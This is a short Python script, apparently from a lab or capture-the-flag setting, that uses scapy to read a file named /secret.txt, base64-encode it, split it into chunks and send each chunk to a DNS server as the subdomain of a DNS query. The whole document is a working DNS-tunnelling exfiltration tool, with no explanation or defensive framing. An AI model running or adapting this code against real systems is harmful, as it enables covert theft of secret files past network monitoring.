import base64
from scapy.all import IP, UDP, DNS, DNSQR, send

with open("/secret.txt", "rb") as file:
    secret = file.read()

encoded = base64.urlsafe_b64encode(secret).decode("ascii")
encoded = encoded.rstrip("=")
chunk_size = 50

chunks = [
    encoded[i:i + chunk_size]
    for i in range(0, len(encoded), chunk_size)
]

if len(chunks) > 65535:
    raise ValueError

packets = []

for txid, chunk in enumerate(chunks, start=1):
    packet = (
        IP(src="172.28.10.12", dst="172.28.10.2")
        / UDP(sport=53000, dport=53)
        / DNS(
            id=txid,
            rd=1,
            qd=DNSQR(
                qname=chunk + ".doesnotexist.com",
                qtype="A"
            )
        )
    )

    if len(bytes(packet[DNS])) > 512:
        raise ValueError

    packets.append(packet)

send(packets, inter=0.15, verbose=False)